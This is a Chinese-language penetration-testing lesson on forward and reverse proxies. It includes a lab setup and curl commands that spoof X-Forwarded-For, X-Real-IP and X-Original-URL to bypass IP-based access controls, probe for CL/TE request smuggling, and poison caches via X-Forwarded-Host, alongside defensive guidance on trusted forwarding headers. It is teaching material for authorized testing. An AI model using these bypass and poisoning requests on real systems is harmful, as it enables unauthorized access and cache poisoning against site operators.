代理与反向代理
========================================

本节导学
----------------------------------------
学完本节，你能分清正向代理、反向代理与隧道三种形态，能用一条 curl 判断目标前面有没有代理、代理信任哪些转发头，能写出"后端按 X-Forwarded-For 做白名单"的绕过请求，并能解释请求走私为什么需要两台设备对报文边界理解不一致。前置是 http/http 的报文与长度语义。真实工作中这一页是绕鉴权、缓存投毒与真实 IP 判定的共同入口。

能做什么
----------------------------------------
代理是位于两个通信端点之间的中间节点，它同时终结并重建连接。因为要重建请求，代理必须重新解释报文，凡是"重解释"的地方就会出现解析差异，而解析差异正是大量代理侧漏洞的根源。四种形态的判据是"谁配置它、它改不改报文"：

- 正向代理：为客户端代言。客户端显式配置代理地址，请求行里带绝对 URI，代理负责出网、做访问控制与审计，出口 IP 由代理决定。
- 反向代理：为服务端代言。客户端以为自己在直连站点，代理按 Host 或路径把请求分发给后端，承担 TLS 卸载、负载均衡、缓存与 WAF 角色。
- 透明代理与显式代理：前者靠策略路由或网关劫持流量，客户端无感；后者依赖客户端配置，两者在日志与真实 IP 判定上行为不同。
- 隧道模式：CONNECT 或 SOCKS 只做字节转发，不做协议级重写，因此不产生应用层头部，可见性也随之下降。

实现按"你在哪一层做转发"选：Nginx 是反向代理与静态服务的主流选择，``proxy_pass`` 的 URI 结尾斜杠会改变路径拼接结果，配置时容易踩坑；HAProxy 四层与七层转发、健康检查与连接限速能力强，常用于入口网关；Envoy 面向服务网格，过滤器链与动态配置能力强，路由匹配规则更细；Squid 是经典正向代理与缓存代理，常被用于出口审计与缓存投毒研究。

代理头部是判定的核心，逐个记住语义：

- ``X-Forwarded-For``：事实标准，逗号分隔的地址列表，最左通常是原始客户端，最右是最近一跳代理。
- ``X-Real-IP``：只保留单个地址，语义由实现自行决定。
- ``Forwarded``\ （（RFC 7239）：标准化版本，带 ``for=``、``proto=``、``by=`` 参数，但部署率低于前两者。
- ``Via``：记录协议版本与代理标识，可暴露内网拓扑与代理软件。
- ``X-Forwarded-Proto``、``X-Forwarded-Host``：影响后端生成的重定向地址与绝对链接，被污染后可导致开放重定向或缓存投毒。

环境准备
----------------------------------------
一个反向代理加一个会打印请求头的后端，就能复现本节全部现象：

::

    docker run -d --name lab-be -p 8080:80 kennethreitz/httpbin
    docker run -d --name lab-ngx -p PORT:80 -v $PWD/nginx.conf:/etc/nginx/conf.d/default.conf nginx:alpine

``nginx.conf`` 里只写一个 ``location / { proxy_pass http://lab-be:80; }``，再加一行 ``proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;``。应看到：``curl -s http://TARGET:PORT/headers`` 返回 JSON，``headers`` 里出现你发过去的头与代理追加的头。

分步实操
----------------------------------------
第一步：判断前面有没有代理
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：看响应头里的代理痕迹，这是最快的指纹。

::

    curl -s -D - -o /dev/null http://TARGET/
    curl -s -D - -o /dev/null https://TARGET/ | grep -Ei 'server|via|x-cache|age|cf-ray'

应看到：``Server: nginx`` 或 ``Via: 1.1 ...`` 或 ``X-Cache``、``Age``、``CF-RAY`` 一类头。判读要点：``Via`` 直接说明链路里有代理；``Age`` 大于 0 说明命中缓存；有 CDN 专用头说明前面至少还有一层边缘节点。

第二步：验证转发头是否被信任
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：自己伪造一个 ``X-Forwarded-For``，看后端会不会采信。

::

    curl -s http://TARGET:PORT/headers -H 'X-Forwarded-For: 127.0.0.1'
    curl -s http://TARGET:PORT/headers -H 'X-Forwarded-For: 127.0.0.1' -H 'X-Real-IP: 127.0.0.1'

应看到：返回 JSON 里 ``X-Forwarded-For`` 变成 ``127.0.0.1, 你的真实地址``\ （（（代理追加）或仅 ``127.0.0.1``\ （（（代理覆盖）。判读要点：如果后端拿这个头做 IP 白名单、限速或后台来源判定，直接构造它就等于绕过；``$proxy_add_x_forwarded_for`` 是"追加"，``$remote_addr`` 是"覆盖"，配置不同结论完全不同。

第三步：绕过基于来源 IP 的限制
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：在授权目标上验证访问控制是否只看头部。

::

    curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/admin
    curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/admin -H 'X-Forwarded-For: 127.0.0.1'
    curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/admin -H 'X-Real-IP: 127.0.0.1'
    curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/admin -H 'X-Original-URL: /admin'

应看到：第一条 403，后几条中若有一条变成 200，说明限制建立在可伪造的输入上。判读要点：``X-Original-URL`` 与 ``X-Rewrite-URL`` 是路径级绕过的老套路，能否生效取决于前置设备是否按它重写路由。

第四步：制造长度歧义验证两跳解析
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：只有"代理加后端"两跳才可能走私，单容器无意义。

::

    printf '0\r\n\r\nGET /admin HTTP/1.1\r\nHost: TARGET\r\n\r\n' | \
      curl -s -i http://TARGET:PORT/ -H 'Transfer-Encoding: chunked' \
           -H 'Content-Length: 4' --data-binary @-

应看到：同一连接上下一条请求被后端当成新请求处理（``/admin`` 的内容出现在响应里），或两端统一回 400。判读要点：出现 400 说明实现一致，出现"多出来的一段响应"说明存在分歧；用长度 0 的块做无害探测，别一上来就塞真实攻击载荷。

第五步：测缓存键是否覆盖关键头
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：找一个会被缓存、且响应受头部影响的页面。

::

    curl -s -D - "http://TARGET:PORT/?cb=RANDOM" -H 'X-Forwarded-Host: OAST_DOMAIN' | head -20
    curl -s -D - "http://TARGET:PORT/?cb=RANDOM" | head -20

应看到：第一条响应里 ``OAST_DOMAIN`` 被反射进正文或 ``Location``；第二条不带该头却仍拿到带 ``OAST_DOMAIN`` 的内容，说明毒已进缓存。判读要点：``X-Cache: hit`` 与增长的 ``Age`` 是最直接的证据；带随机 ``cb`` 是为了拿到干净的缓存槽位。

验证与判读
----------------------------------------
成功判据：你能说出目标前面有几层、每层信任哪些头、缓存键包含什么。失败时先查三件事：

1. 请求是否真的经过代理（``curl -v`` 看连接对象与 ``Via``）。
2. 后端是否自己清洗了头部（很多框架默认不信任转发头）。
3. 缓存是否真的启用（``Age`` 不增长说明没缓存，投毒无从谈起）。

信任链与真实 IP 判定原则：真实 IP 只能由"自己可控的那一跳"写入，其余一律不可信。入口代理在转发前先删除客户端自带的 ``X-Forwarded-For``，再按需追加；后端按信任跳数倒着数，只信任最后 N 个代理追加的条目，而不是直接取最左值；多级代理时给每一跳打标识，或改用 PROXY protocol 在传输层携带源地址；只允许来自代理网段的请求携带这些头部。

常见坑
----------------------------------------
- 直接取 ``X-Forwarded-For`` 最左值当客户端 IP：那一段完全由客户端控制。
- 认为 ``X-Real-IP`` 有标准语义：它没有，行为看实现。
- 单容器里测走私：没有第二台设备，永远看不到分歧。
- 忽略 ``proxy_pass`` 结尾斜杠：``/api`` 与 ``/api/`` 拼出的路径不同，测出的结论会错。
- 把 ``Forwarded`` 当已普及：多数老设备只认 ``X-Forwarded-*``。

练习
----------------------------------------
1. 用响应头判断一个站点前面有几层代理或 CDN，写出你的依据。
2. 在自己搭的 nginx 上分别用"追加"和"覆盖"两种方式设置 ``X-Forwarded-For``，对比后端看到的取值。
3. 用随机 ``cb`` 参数测一个页面是否被缓存，并说明缓存键包含哪些输入。
4. 构造一条同时带 CL 与 TE 的请求，记录状态码并判断属于"一致"还是"分歧"。
5. 组合题：某后台只允许内网 IP 访问且置于 CDN 之后，写出三条可能的绕过路径与对应的防护建议。

小结
----------------------------------------
代理的价值来自"重新解释报文"，风险也来自同一处。判据是转发头、缓存键与长度语义，动作是先看响应头指纹，再逐个头验证是否被信任。

参考链接
----------------------------------------
- `RFC 7239 Forwarded HTTP Extension <https://www.rfc-editor.org/rfc/rfc7239>`_
- `PortSwigger: HTTP request smuggling <https://portswigger.net/web-security/request-smuggling>`_
- `nginx proxy module <https://nginx.org/en/docs/http/ngx_http_proxy_module.html>`_
- `HAProxy configuration manual <https://docs.haproxy.org/>`_